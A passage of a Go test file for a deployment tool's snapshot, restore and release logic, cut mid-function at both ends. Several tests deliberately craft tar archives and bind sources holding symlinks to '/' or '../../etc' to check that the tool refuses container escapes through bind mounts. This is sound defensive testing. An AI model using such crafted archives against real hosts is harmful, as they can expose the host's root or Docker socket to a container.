	// The second release's own tar must be done: still running, it would
	// prune the orphan once the third release removed the first, before
	// this test holds the image lock.
	s.waitReleaseTars()
	// The third release prunes the first, whose snapshot is then nobody's:
	// its detached tar, held in its tars until told to go on, prunes it
	// once the activation ended.
	started := filepath.Join(t.TempDir(), "started")
	if out, code := s.run([]string{"FAKE_SLOW_TAR=" + started}, "@prod", "--release"); code != 0 {
		t.Fatalf("the third release (%d):\n%s", code, out)
	}
	// The tar is detached: the release may return before it gets there.
	for start := time.Now(); !fileExists(started) && time.Since(start) < startWait; time.Sleep(50 * time.Millisecond) {
	}
	if !fileExists(started) || fileExists(filepath.Join(s.root, "shop", "prod", "releases", first)) {
		t.Fatalf("the detached tar not started (%v), or the first release kept (%v)", fileExists(started), fileExists(filepath.Join(s.root, "shop", "prod", "releases", first)))
	}
	lock, err := os.OpenFile(filepath.Join(s.root, remote.ImagesLock), os.O_WRONLY|os.O_CREATE, 0o644)
	if err != nil {
		t.Fatal(err)
	}
	if err := syscall.Flock(int(lock.Fd()), syscall.LOCK_EX); err != nil {
		t.Fatal(err)
	}
	write(t, started+".go", "", 0o644)
	time.Sleep(3 * time.Second)
	if !fileExists(orphan) {
		t.Errorf("the first release's snapshot %s was removed, its images freed, while the server's image lock was held by someone else", rs[0].id)
	}
	lock.Close()
	for start := time.Now(); fileExists(orphan); time.Sleep(100 * time.Millisecond) {
		if time.Since(start) > startWait {
			t.Fatalf("the first release's snapshot %s not pruned once the image lock was free", rs[0].id)
		}
	}
}

// A mirror take's tar step that fails on its last tar (Docker answering
// an error, a disk full) leaves its .tmp with the manifest, the listing
// and every tar file, the last one cut, named by the mirror's marker; a
// take queued behind it (another operator's, a cron's) then rewrites the
// mirror and the marker in its own stopped pass. The next take finds that
// .tmp complete but for the marker, and must not take it for a take
// without a mirror cut before its rename: renamed into place, it is a
// snapshot that lists as taken, counts towards keep (pruning a good one
// for it) and restores as nothing. Whatever ends up renamed must restore.
func TestSnapshotLeftoverCutTar(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.mirrored("prod")
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	left := remote.NextReleaseID(time.Now(), []string{m[1]})
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps, m[1]), filepath.Join(snaps, left+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	// Its last tar cut inside its second block (tar pads a whole archive
	// to its record size, so a cut must land inside a member); the marker
	// names the later take.
	cut := filepath.Join(snaps, left+".tmp", remote.SnapshotData, "mnt.storage.tar.zst")
	if err := os.Truncate(cut, 700); err != nil {
		t.Fatal(err)
	}
	if got := readString(filepath.Join(snaps, remote.SnapshotMirror, remote.SnapshotComplete)); strings.TrimSpace(got) != m[1] {
		t.Fatalf("the marker names %q, not the take %s", got, m[1])
	}
	s.logs()
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 {
		t.Fatalf("the take after it (%d):\n%s", code, out)
	}
	if !fileExists(filepath.Join(snaps, left)) {
		return
	}
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", left, "--yes"); code != 0 {
		t.Errorf("the finished snapshot %s is listed but does not restore (%d):\n%s", left, code, out)
	}
}

// With release snapshots on, a restore, full or --no-code, first takes a
// snapshot of the data it replaces, of the release current then: the
// restore undone by restoring that one. Its data comes back, its record
// clean, the restored snapshot kept.
func TestRestoreTakesReleaseSnapshot(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{}, {"--no-code"}} {
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: {enabled: true, keep: all}}}")
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		m := snapshotID.FindStringSubmatch(out)
		if code != 0 || m == nil {
			t.Fatalf("%v: take (%d):\n%s", args, code, out)
		}
		write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "changed\n", 0o644)
		before := s.current("prod")
		snaps := snapshotPaths{snaps: filepath.Join(s.root, "shop", "prod", "snapshots")}
		s.logs()
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if code != 0 || readString(filepath.Join(s.mnt("prod"), "storage", "file.txt")) != "from prod\n" {
			t.Fatalf("%v: restore (%d):\n%s", args, code, out)
		}
		// What the snapshot of the replaced data left stopped stays down
		// for the restore's data step: never started on the data about to
		// be replaced, to be stopped again.
		if docker, _ := s.logs(); strings.Contains(out, "left stopped") || strings.Count(docker, "stop db app") != 1 {
			t.Errorf("%v: the services started between the snapshot and the restore's data:\n%s\n%s", args, out, docker)
		}
		var rs []releaseSnapshot
		for start := time.Now(); time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
			if rs = releaseSnapshots(snaps); len(rs) == 1 {
				break
			}
		}
		if len(rs) != 1 || "releases/"+rs[0].release != before {
			t.Fatalf("%v: release snapshots %+v, want one of %s:\n%s", args, rs, before, out)
		}
		if got := strings.Join(tarNames(t, filepath.Join(snaps.snaps, rs[0].id, "data", "mnt.storage.tar.zst")), " "); !strings.Contains(got, "storage/file.txt") {
			t.Errorf("%v: the replaced data's tar: %s", args, got)
		}
		if rec := readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")); rec != "" || fileExists(filepath.Join(s.root, "shop", "prod", remote.SyncIncompleteFile)) {
			t.Errorf("%v: the record or the mark left:\n%s", args, rec)
		}
		if !fileExists(filepath.Join(snaps.snaps, m[1], remote.SnapshotManifest)) {
			t.Errorf("%v: the restored snapshot went", args)
		}
	}
}

// The reflink check tries one file of each entry and volume; where it
// passes and the clone then fails on another (a filesystem mounted inside
// an entry, a btrfs nodatacow file), the take must still be possible: the
// services are stopped already, and its tars can come from the stopped
// data, as a take without a mirror's. Otherwise every take fails the same
// way, with nothing to turn reflinks off, and with release snapshots on
// every release fails before its switch.
func TestSnapshotReflinkCloneFails(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.snapshotted("prod", "true", false)
	s.releaseProd(nil)
	env := []string{"FAKE_REFLINK=1", "FAIL_CLONE=1"}
	if out, code := s.run(env, "@prod", "--snapshot"); code != 0 {
		t.Errorf("a take whose clone fails after the check passed (%d):\n%s", code, out)
	}
	if out, code := s.run(env, "@prod", "--release"); code != 0 {
		t.Errorf("a release whose release snapshot's clone fails after the check passed (%d):\n%s", code, out)
	}
}

// A snapshot devopsy says it took restores. Data holding a FIFO (a mail
// queue's public/pickup, say): a take with a mirror leaves it out (the
// mirror's rsync --no-D), one without a mirror or by reflinks tars it, and
// a restore's check refuses any member but files, directories and links.
// Data holding a hard link to a symbolic link (a tree made with cp -al,
// GNU ln's default -P on a link) likewise: GNU tar archives the second
// name as a hard link to the link, which a restore's check refuses. And
// symbolic links whose target is absolute or leaves the entry, which the
// restore's check (an import's) refuses, while the take holds them.
func TestSnapshotFIFORestores(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name string
		make func(storage string) error
	}{
		{"a FIFO", func(storage string) error { return syscall.Mkfifo(filepath.Join(storage, "pickup"), 0o644) }},
		{"a hard link to a symbolic link", func(storage string) error {
			if err := os.Symlink("file.txt", filepath.Join(storage, "current")); err != nil {
				return err
			}
			// link(2) on a symbolic link links the link itself, as ln -P.
			return os.Link(filepath.Join(storage, "current"), filepath.Join(storage, "current.bak"))
		}},
		// Links an application makes as it sees its files in the container:
		// absolute (to where the entry is mounted there, or anywhere),
		// dangling, or relative to a sibling mount. Data like any other: a
		// take holds them, and its restore must give them back.
		{"an absolute symbolic link", func(storage string) error {
			return os.Symlink("/var/www/files/file.txt", filepath.Join(storage, "latest"))
		}},
		{"a relative symbolic link out of its entry", func(storage string) error {
			return os.Symlink("../cache/thumb.png", filepath.Join(storage, "thumb"))
		}},
	} {
		for _, env := range [][]string{nil, {"FAKE_REFLINK=1"}} {
			s := newSyncSetup(t)
			s.releaseProd(nil)
			if err := c.make(filepath.Join(s.mnt("prod"), "storage")); err != nil {
				t.Fatalf("%s: %v", c.name, err)
			}
			out, code := s.run(env, "@prod", "--snapshot")
			m := snapshotID.FindStringSubmatch(out)
			if code != 0 || m == nil {
				continue
			}
			if out, code := s.run(env, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes"); code != 0 {
				t.Errorf("%s, %v: snapshot %s taken, its restore refused (%d):\n%s", c.name, env, m[1], code, out)
			}
		}
	}
}

// Docker resolves bind sources at every start, so in a release on a
// server nothing starts while one leads out of its entry through a link
// in the data as it is (one place every start goes through: a project's
// command, here a plain up, and devopsy's own compose calls), whatever
// brought the link. A start with the link gone goes on.
func TestStartRefusesLeavingBinds(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	link := filepath.Join(s.mnt("prod"), "storage", "public")
	if err := os.Symlink("/", link); err != nil {
		t.Fatal(err)
	}
	s.logs()
	out, code := s.run(nil, "@prod", "up", "-d")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "nothing started") || !strings.Contains(out, "app mounts ./mnt/storage/public -> / through a symbolic link out of its entry") || strings.Contains(docker, " up -d") {
		t.Errorf("an up with mnt/storage/public a link to / (%d):\n%s\n%s", code, out, docker)
	}
	// compose cp mounts the container's bind sources on the host afresh,
	// running or stopped (Docker 29.8: a file copied into a bind whose
	// source became a link to / landed in the host's /tmp as root), so it
	// is a start to the gate too.
	out, code = s.run(nil, "@prod", "cp", "file.txt", "app:/tmp/file.txt")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "app mounts ./mnt/storage/public -> / through a symbolic link out of its entry") || strings.Contains(docker, " cp ") {
		t.Errorf("a cp with mnt/storage/public a link to / (%d):\n%s\n%s", code, out, docker)
	}
	if err := os.Remove(link); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(nil, "@prod", "up", "-d"); code != 0 {
		t.Errorf("an up with the link gone (%d):\n%s", code, out)
	}
}

// A restore writes the manifest's entries a service with data of the
// code mounts, never one the manifest names alone.
func TestRestoredEntries(t *testing.T) {
	t.Parallel()
	m := &manifest{entries: []string{"db", "files", "old"}}
	services := []cli.SyncService{
		{Name: "db", HasData: true, Dirs: []string{"db"}},
		{Name: "web", Dirs: []string{"files"}},
		{Name: "app", HasData: true, Dirs: []string{"files", "logs"}},
	}
	if got := restoredEntries(m, services); !slices.Equal(got, []string{"db", "files"}) {
		t.Errorf("restoredEntries: %v, want [db files]", got)
	}
}

// A --no-code restore runs no mounts check, and keeps as they are the
// entries its snapshot does not carry: a link there making a bind source
// lead out of its entry (storage/public -> /, app without data binding
// mnt/storage and mnt/storage/public) is refused before anything stops,
// as a release would refuse it, rather than started on by the restore.
func TestRestoreKeptLinkAtBindSource(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP=none\nFAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	s.logs()
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
	docker, _ := s.logs()
	if code == 0 || !strings.Contains(out, "app mounts ./mnt/storage/public -> / through a symbolic link out of its entry") || strings.Contains(docker, " stop ") {
		t.Errorf("a --no-code restore keeping a link out of its entry at a bind source (%d):\n%s\n%s", code, out, docker)
	}
}

// A snapshot's symbolic links may lead anywhere, but not where Docker
// follows them on the host: a bind source below an entry nobody owns
// (allowed: such an entry is the deploy user's, written from the host,
// the mounts check's decided scope). An imported snapshot is anyone's
// tar (--snapshots import checks it as a restore does, anyTarget), and a
// --no-code restore runs none of its code: its tar making
// mnt/storage/public, which web bind-mounts, a link to / has Docker
// mount the host's root (or /var/run, with the Docker socket) into that
// container at its next start. Before anyTarget the restore's check
// refused it, as an import's does.
func TestRestoreLinkAtBindSource(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	// app has data in mnt/storage (no owner) and binds mnt/storage/public
	// too, as a web server beside it would.
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	out, code := s.run(nil, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	// The snapshot's tar of storage, as a crafted one has it (the fake's
	// tars are plain): storage/public -> /.
	tarFile := filepath.Join(s.root, "shop", "prod", "snapshots", m[1], "data", "mnt.storage.tar.zst")
	data, err := os.ReadFile(tarFile)
	if err != nil {
		t.Fatal(err)
	}
	// The same written relative, climbing out of mnt (../../etc, as an
	// app's link to its release's tree is): refused alike, said, never a
	// crash of the check.
	for _, link := range []string{"/", "../../etc"} {
		var b bytes.Buffer
		tw := tar.NewWriter(&b)
		for tr := tar.NewReader(bytes.NewReader(data)); ; {
			h, err := tr.Next()
			if err == io.EOF {
				break
			}
			if err != nil {
				t.Fatal(err)
			}
			if err := tw.WriteHeader(h); err != nil {
				t.Fatal(err)
			}
			if _, err := io.Copy(tw, tr); err != nil {
				t.Fatal(err)
			}
		}
		if err := tw.WriteHeader(&tar.Header{Name: "storage/public", Typeflag: tar.TypeSymlink, Linkname: link, Mode: 0o777}); err != nil {
			t.Fatal(err)
		}
		if err := tw.Close(); err != nil {
			t.Fatal(err)
		}
		write(t, tarFile, b.String(), 0o600)
		out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--no-code", "--yes")
		if target, err := os.Readlink(filepath.Join(s.mnt("prod"), "storage", "public")); err == nil {
			t.Errorf("the restore (%d) made mnt/storage/public, a bind source of app below its entry, a link to %s: Docker mounts that path of the host:\n%s", code, target, out)
		}
		if code == 0 || strings.Contains(out, "panic:") || !strings.Contains(out, "bind-mounts mnt/storage/public, which the tar's links make a path that") {
			t.Errorf("the restore of a snapshot whose storage/public -> %s, a bind source of app (%d): not refused as a link out of its entry:\n%s", link, code, out)
		}
	}

	// A link the deploy user made in the entry nobody owns, at that bind
	// source and leading within the entry (storage/public -> v1, as
	// certs/current -> 2026-10): Docker follows it to mnt/storage/v1,
	// nothing of the host's, and the release ran on it. Its own
	// snapshot restores, the link as it was.
	s = newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	write(t, filepath.Join(s.mnt("prod"), "storage", "v1", "index.html"), "v1\n", 0o644)
	if err := os.Symlink("v1", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	out, code = s.run(nil, "@prod", "--snapshot")
	m = snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take with a link inside its entry (%d):\n%s", code, out)
	}
	for _, args := range [][]string{{"--no-code"}, {}} {
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if target, _ := os.Readlink(filepath.Join(s.mnt("prod"), "storage", "public")); code != 0 || target != "v1" {
			t.Errorf("%v: the restore of a snapshot whose link at a bind source leads within its entry (%d), the link %q:\n%s", args, code, target, out)
		}
	}
	// The same link written through the entry's name (storage/public ->
	// ../storage/v1): the kernel, Docker and the release's mounts check
	// (LeavingBinds) all take it to mnt/storage/v1, within the entry, and
	// a release goes live on it; its own snapshot restores too.
	if err := os.Remove(filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("../storage/v1", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(nil, "@prod", "--release"); code != 0 {
		t.Fatalf("a release on storage/public -> ../storage/v1 (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--snapshot")
	m = snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take with ../storage/v1 (%d):\n%s", code, out)
	}
	for _, args := range [][]string{{"--no-code"}, {}} {
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if target, _ := os.Readlink(filepath.Join(s.mnt("prod"), "storage", "public")); code != 0 || target != "../storage/v1" {
			t.Errorf("%v: the restore of a snapshot whose link at a bind source leads within its entry through its name (%d), the link %q:\n%s", args, code, target, out)
		}
	}

	// A full restore checks the code it brings back, which here has no
	// such bind (the fake's config: app binds mnt/storage/public unless
	// the code holds nobind). The link stays in the data, and the
	// rollback after it, back to the release before (a rollback target,
	// as docs/snapshots.md says), binds mnt/storage/public again: Docker mounts
	// the host's root there, nothing refusing it.
	s = newSyncSetup(t)
	write(t, s.log+".shop-prod", "[ \"$1\" = compose ] && [ \"$2\" = -f ] && [ -e \"$(dirname \"$3\")/nobind\" ] || FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.envConfig("prod", "{rollback: deploy}")
	s.releaseProd(nil)
	before := s.current("prod")
	out, code = s.run(nil, "@prod", "--snapshot")
	m = snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	snap := filepath.Join(s.root, "shop", "prod", "snapshots", m[1])
	write(t, filepath.Join(snap, remote.CodeDir, ".devopsy", "nobind"), "", 0o644)
	tarFile = filepath.Join(snap, "data", "mnt.storage.tar.zst")
	data, err = os.ReadFile(tarFile)
	if err != nil {
		t.Fatal(err)
	}
	var b bytes.Buffer
	tw := tar.NewWriter(&b)
	for tr := tar.NewReader(bytes.NewReader(data)); ; {
		h, err := tr.Next()
		if err == io.EOF {
			break
		}
		if err != nil {
			t.Fatal(err)
		}
		if err := tw.WriteHeader(h); err != nil {
			t.Fatal(err)
		}
		if _, err := io.Copy(tw, tr); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.WriteHeader(&tar.Header{Name: "storage/public", Typeflag: tar.TypeSymlink, Linkname: "/", Mode: 0o777}); err != nil {
		t.Fatal(err)
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	write(t, tarFile, b.String(), 0o600)
	if out, code := s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes"); code != 0 {
		t.Fatalf("the full restore of code without the bind (%d):\n%s", code, out)
	}
	out, code = s.run(nil, "@prod", "--rollback")
	if target, err := os.Readlink(filepath.Join(s.mnt("prod"), "storage", "public")); code == 0 && err == nil && s.current("prod") == before {
		t.Errorf("the rollback to %s, which binds mnt/storage/public, went live on the restored link to %s: Docker mounts that path of the host:\n%s", before, target, out)
	}

	// A full restore is no rollback, though it runs a rollback's mounts
	// check (--check-mounts restored) against the data it is about to
	// replace: with such a link in the data now, and a snapshot of
	// storage taken before it, the restore that would put storage back
	// whole (the link gone) must go through, or at least say what it
	// refuses, a restore, not a rollback the operator never asked for.
	s = newSyncSetup(t)
	write(t, s.log+".shop-prod", "FAKE_APP_MOUNT2=/storage/public\n", 0o644)
	s.releaseProd(nil)
	out, code = s.run(nil, "@prod", "--snapshot")
	m = snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	if err := os.Symlink("/", filepath.Join(s.mnt("prod"), "storage", "public")); err != nil {
		t.Fatal(err)
	}
	out, code = s.run(nil, "@prod", "--snapshots", "restore", m[1], "--yes")
	if strings.Contains(out, "refuses the rollback") {
		t.Errorf("the full restore of a snapshot without the link (%d) refused as a rollback:\n%s", code, out)
	}
}

// A restore with release snapshots on whose data step refuses, nothing
// restored (here mnt/storage a file now, a directory in the snapshot),
// leaves the services running: what its snapshot of the data it replaces
// stopped starts again, as before any stop a refusal does.
func TestRestoreRefusedStartsReleaseSnapshotSet(t *testing.T) {
	t.Parallel()
	for _, args := range [][]string{{}, {"--no-code"}} {
		s := newSyncSetup(t)
		s.envConfig("prod", "{releases: {keep: 3}, snapshots: {release: {enabled: true, keep: all}}}")
		s.releaseProd(nil)
		out, code := s.run(nil, "@prod", "--snapshot")
		m := snapshotID.FindStringSubmatch(out)
		if code != 0 || m == nil {
			t.Fatalf("%v: take (%d):\n%s", args, code, out)
		}
		if err := os.RemoveAll(filepath.Join(s.mnt("prod"), "storage")); err != nil {
			t.Fatal(err)
		}
		write(t, filepath.Join(s.mnt("prod"), "storage"), "a file now\n", 0o644)
		s.logs()
		out, code = s.run(nil, append([]string{"@prod", "--snapshots", "restore", m[1], "--yes"}, args...)...)
		if code == 0 || !strings.Contains(out, "nothing restored") {
			t.Fatalf("%v: a restore over an entry of another kind (%d):\n%s", args, code, out)
		}
		if down := strings.Fields(readString(s.log + ".stopped.shop-prod")); len(down) > 0 {
			t.Errorf("%v: nothing restored, and %v left stopped (record: %q):\n%s", args, down, readString(filepath.Join(s.root, "shop", "prod", ".devopsy-sync.services")), out)
		}
	}
}

// The leftovers step, the first act of a snapshot lock's holder, settles what an earlier take
// left to its end whatever signal comes (interruptible, set before it): a take cut after its
// stopped pass is finished from its clone, its record's end and its note written whole, though a
// TERM came while it tarred; killed there, it would leave a .tmp half tarred and an end half done.
func TestSnapshotLeftoversGoOnThroughASignal(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	reflink := []string{"FAKE_REFLINK=1"}
	out, code := s.run(reflink, "@prod", "--snapshot")
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil {
		t.Fatalf("take (%d):\n%s", code, out)
	}
	cut := remote.NextReleaseID(time.Now(), manualSnapshots(snapshotPaths{snaps: snaps}))
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps, m[1]), filepath.Join(snaps, cut+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	tars, _ := filepath.Glob(filepath.Join(snaps, cut+".tmp", "data", "*.tar.zst"))
	for _, f := range tars {
		os.Remove(f)
	}
	clone := filepath.Join(snaps, ".clone", cut)
	write(t, filepath.Join(clone, "mnt", "storage", "file.txt"), "cloned\n", 0o644)
	write(t, filepath.Join(clone, "mnt", "db", "ibdata"), "rows\n", 0o644)
	write(t, filepath.Join(clone, remote.SnapshotComplete), cut+"\n", 0o600)
	hold := filepath.Join(t.TempDir(), "tar")
	prod := filepath.Join(s.root, "shop", "prod", "current")
	cmd := exec.Command(binary, remote.SnapshotStepFlag, "leftovers")
	cmd.Dir = prod
	cmd.Env = append(append([]string{}, s.env...), "PWD="+prod, "COMPOSE_PROJECT_NAME=shop-prod", "FAKE_REFLINK=1", "FAKE_RUN_WAIT="+hold, "FAKE_RUN_WAIT_ON=-tar ")
	var said bytes.Buffer
	cmd.Stdout, cmd.Stderr = &said, &said
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	waitFile(t, hold, "the leftover's tar", startWait, func() string { return said.String() })
	_ = cmd.Process.Signal(syscall.SIGTERM)
	write(t, hold+".go", "", 0o644)
	err := cmd.Wait()
	if err != nil || !fileExists(filepath.Join(snaps, cut, remote.SnapshotManifest)) || fileExists(filepath.Join(snaps, cut+".tmp")) {
		t.Errorf("the leftovers step signalled while it finished a take (%v): snapshot in place %v, .tmp left %v:\n%s", err,
			fileExists(filepath.Join(snaps, cut, remote.SnapshotManifest)), fileExists(filepath.Join(snaps, cut+".tmp")), said.String())
	}
}

// Where the data clones by reflinks, a take clones it while stopped (no
// first pass, whatever its mirror setting), makes the tars from the clone
// once the services are back, and removes the clone; a mirror left from
// before goes. A take cut after its clone is finished from it by the
// next; a release's snapshot clones the same way.
func TestSnapshotReflink(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.mirrored("prod")
	s.releaseProd(nil)
	snaps := filepath.Join(s.root, "shop", "prod", "snapshots")
	// A mirror from a take before the data moved onto reflinks.
	if out, code := s.run(nil, "@prod", "--snapshot"); code != 0 || !fileExists(filepath.Join(snaps, remote.SnapshotMirror)) {
		t.Fatalf("a take with a mirror (%d):\n%s", code, out)
	}
	s.logs()
	reflink := []string{"FAKE_REFLINK=1"}
	out, code := s.run(reflink, "@prod", "--snapshot")
	docker, _ := s.logs()
	m := snapshotID.FindStringSubmatch(out)
	if code != 0 || m == nil || strings.Contains(docker, "-mirror-0") || !strings.Contains(out, "removing the snapshots' mirror") || fileExists(filepath.Join(snaps, remote.SnapshotMirror)) {
		t.Fatalf("take (%d), a first pass or the mirror kept:\n%s\n%s", code, out, docker)
	}
	rest := docker
	for _, want := range []string{"-reflink ", "stop db app", "-clone ", "start db app", "-tar ", "-unclone "} {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order:\n%s", want, docker)
		}
		rest = rest[i+len(want):]
	}
	if got := strings.Join(tarNames(t, filepath.Join(snaps, m[1], "data", "mnt.storage.tar.zst")), " "); !strings.Contains(got, "storage/file.txt") || !strings.Contains(readString(filepath.Join(snaps, m[1], remote.SnapshotManifest)), "copy\treflink\n") || fileExists(filepath.Join(s.root, "shop", "prod", "snapshots", ".clone", m[1])) {
		t.Errorf("the snapshot from its clone: %s\n%s", got, readString(filepath.Join(snaps, m[1], remote.SnapshotManifest)))
	}
	if out, code := s.run(reflink, "@prod", "--snapshots"); code != 0 || !strings.Contains(out, "the last take cloned the data by reflinks") {
		t.Errorf("--snapshots (%d):\n%s", code, out)
	}

	// Cut after its clone: finished from it.
	cut := remote.NextReleaseID(time.Now(), manualSnapshots(snapshotPaths{snaps: snaps}))
	if out, err := exec.Command("cp", "-a", filepath.Join(snaps, m[1]), filepath.Join(snaps, cut+".tmp")).CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	tars, _ := filepath.Glob(filepath.Join(snaps, cut+".tmp", "data", "*.tar.zst"))
	for _, f := range tars {
		os.Remove(f)
	}
	clone := filepath.Join(snaps, ".clone", cut)
	write(t, filepath.Join(clone, "mnt", "storage", "file.txt"), "cloned\n", 0o644)
	write(t, filepath.Join(clone, "mnt", "db", "ibdata"), "rows\n", 0o644)
	write(t, filepath.Join(clone, remote.SnapshotComplete), cut+"\n", 0o600)
	if out, code := s.run(reflink, "@prod", "--snapshot"); code != 0 || !strings.Contains(out, "finishing snapshot "+cut) || !fileExists(filepath.Join(snaps, cut, "data", "mnt.storage.tar.zst")) || fileExists(clone) {
		t.Errorf("the cut take not finished from its clone (%d):\n%s", code, out)
	}

	// A clone without its .tmp (a take killed outright during its clone,
	// or after its rename, before its clone went): nobody's, removed by
	// the next take, there no .tmp at all.
	left := filepath.Join(snaps, ".clone", "20200101000000")
	write(t, filepath.Join(left, "mnt", "db", "ibdata"), "old rows\n", 0o644)
	// And the check's test file (cp --reflink of one data file, removed
	// by the check itself), left by a check killed outright (a reboot
	// during it): it shares the file's blocks, which it keeps as the
	// service writes over them, up to the file's size, for good.
	probe := filepath.Join(snaps, ".clone", ".reflink.4242")
	write(t, probe, "half of ibdata\n", 0o600)
	// And a restore check's FIFO directory a devopsy killed outright left
	// (unzstd), never one whose devopsy runs (this test's, standing in).
	deadFifo, liveFifo := filepath.Join(snaps, ".fifo.2147483646"), filepath.Join(snaps, ".fifo."+strconv.Itoa(os.Getpid()))
	write(t, filepath.Join(deadFifo, "tar"), "", 0o600)
	write(t, filepath.Join(liveFifo, "tar"), "", 0o600)
	if out, code := s.run(reflink, "@prod", "--snapshot"); code != 0 || fileExists(left) || fileExists(probe) || fileExists(deadFifo) || !fileExists(liveFifo) {
		t.Errorf("a leftover clone, check file or FIFO kept, or a live FIFO removed (%d, there: %v %v %v %v):\n%s", code, fileExists(left), fileExists(probe), fileExists(deadFifo), fileExists(liveFifo), out)
	}

	// A release's snapshot, cloned.
	s2 := newSyncSetup(t)
	s2.snapshotted("prod", "true", false)
	s2.releaseProd(nil)
	s2.logs()
	if out, code := s2.run(reflink, "@prod", "--release"); code != 0 {
		t.Fatalf("a release (%d):\n%s", code, out)
	}
	docker, _ = s2.logs()
	snaps2 := snapshotPaths{snaps: filepath.Join(s2.root, "shop", "prod", "snapshots")}
	for start := time.Now(); len(releaseSnapshots(snaps2)) == 0 && time.Since(start) < startWait; time.Sleep(100 * time.Millisecond) {
	}
	if rs := releaseSnapshots(snaps2); len(rs) != 1 || !strings.Contains(docker, "-clone ") {
		t.Errorf("a release's snapshot, cloned: %+v\n%s", rs, docker)
	}
}

// A release that syncs runs no partialGuard: the sync's prepare settles a
// killed holder's files, after the switch. With release snapshots on, the
// snapshot of what the release replaces is taken before that, and must
// not be one of the half-synced data a settle is about to mark (a
// restore of it clears marks: it would restore as complete), as a take
// and a plain release settle first; the mark then skips it, said.
func TestReleaseSyncSettlesBeforeReleaseSnapshot(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.childSnapshotted()
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release"); code != 0 {
		t.Fatalf("dev's first release (%d):\n%s", code, out)
	}
	s.logs()
	dev := filepath.Join(s.root, "shop", "dev")
	write(t, filepath.Join(dev, remote.SyncTakenFile), "devopsy@one:prod 1.2\n", 0o644)
	out, code := s.run(nil, "@dev", "--release-sync", "--yes")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "left its files") || fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
		t.Fatalf("a release that syncs over a killed holder's files (%d):\n%s\n%s", code, out, docker)
	}
	rs := releaseSnapshots(snapshotPaths{snaps: filepath.Join(dev, "snapshots")})
